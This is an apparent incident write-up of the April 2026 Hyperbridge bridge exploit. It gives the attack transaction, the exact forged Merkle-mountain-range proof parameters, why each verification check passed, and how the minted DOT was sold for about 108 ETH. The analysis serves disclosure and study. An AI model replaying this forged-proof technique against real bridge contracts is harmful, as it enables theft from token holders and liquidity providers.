Hyperbridge — proof of concept

No exploit repository or script was published; the implementation lives in two contracts deployed inside the
attack transaction. What is public is the transaction itself and the calldata it carried, which is a complete
description of the forged proof.

The exploit transaction

  2026-04-13 03:55:23 UTC   Ethereum block 24,868,295
  tx                        0x240aeb9a8b2aabf64ed8e1e480d3e7be140cf530dc1e5606cb16671029401109
  attacker EOA              0xC513E4f5D7a93A1Dd5B7C4D9f6cC2F52d2F1F8E7 (funded via Railgun and Synapse)
  created in the same tx    master 0x518AB393…, helper 0x31a165a956842aB783098641dB25C7a9067ca9AB
  call                      HandlerV1.handlePostRequests(host = 0x792A6236AF69787C40cf76B69B4C8c7b28c4Ca20,
                            request) — selector 0x9d38eb35
  gas cost                  ~0.000339 ETH

The forged proof, exactly as supplied

  proof.height          = (3367, 9775932)        an already-stored state commitment for POLKADOT-3367
  proof.leafCount       = 1
  proof.multiproof      = [0x466dddba7e9a84a0f2632b59be71b8bd489e3334a1314a61253f8b827c9d3a36]
                        = the overlayRoot already stored for that height
  requests[0].kIndex    = 0
  requests[0].index     = 1                      out of range for a one-leaf tree
  requests[0].request   source = "POLKADOT-3367", dest = "EVM-1",
                        to = 0xFd413e3AFe560182C4471F4d143A96d3e259B6dE,
                        body[0] = 0x04 (ChangeAssetAdmin), assetId = DOT, newAdmin = helper,
                        timeoutTimestamp = 0 ("no timeout")

Why each predicate passed (src.md §1)

  dest        host.host() is "EVM-1", so the destination check passes.
  timeout     Message.timeout(0) means no deadline, so the expiry check passes.
  replay      host.requestReceipts(request.hash()) is 0x0 because this exact request body was never seen —
              HandlerV1 tracks the request hash, not the (request, proof) pair.
  challenge   EthereumHost.challengePeriod() was 0 on this deployment, so the delay check short-circuits.
  proof       leaf.index = 1 is fed to MmrLeaf(kIndex, index, commitment). CalculateRoot takes the one-leaf
              fast path only when leaf_index == 0; with 1 it iterates, leavesForSubtree splits at the subtree
              boundary 1 with the condition leafIndex <= leaves[p].leaf_index, the subtree ends up empty, and
              CalculateRoot pushes next(proofIter) — the attacker's multiproof[0] — as the peak. The computed
              root is the expected root, VerifyProof returns true, and the forged request's own commitment is
              never part of the computation (src.md §2-3).

Consequence

  TokenGateway.onAccept decodes action 0x04 and calls handleChangeAssetAdmin (src.md §4). It checks only that
  request.source equals host.hyperbridge(), then calls DOT.changeAdmin(helper) on the ERC-6160 bridged DOT
  token 0x8d010bf9C26881788b4e6bf5Fd1bdC358c8F90b8. ERC-6160 makes the new admin a role admin for
  MINTER_ROLE and BURNER_ROLE, so the helper immediately minted 1,000,000,000 DOT (1e27 raw units) against a
  pre-attack supply of 356,466.04153486015 — 2,805x inflation in one call.

Cash-out, inside the same transaction

  approve 1e27 DOT to OdosRouter V3 -> Uniswap V4 PoolManager -> 108.206143512481490001 ETH
  forwarded through ExploitMaster to the attacker EOA; net of gas 108.20580483152307 ETH.
  Bridged DOT fell from ~$1.22 to ~$0.00013 within minutes; realised value ~$237,000 — the liquidity, not the
  vulnerability, was the limit on how much of the 1 billion could be sold.

Other transactions in the same campaign

  A smaller extraction through Token Gateway preceded the main attack by about an hour, and the identical
  TokenGateway.onAccept() route was reused against MANTA (~211K) and CERE (~23B) tokens. A $500 test transaction
  was sent about fifteen minutes before the main attack; Hypernative flagged the deployer at that point.
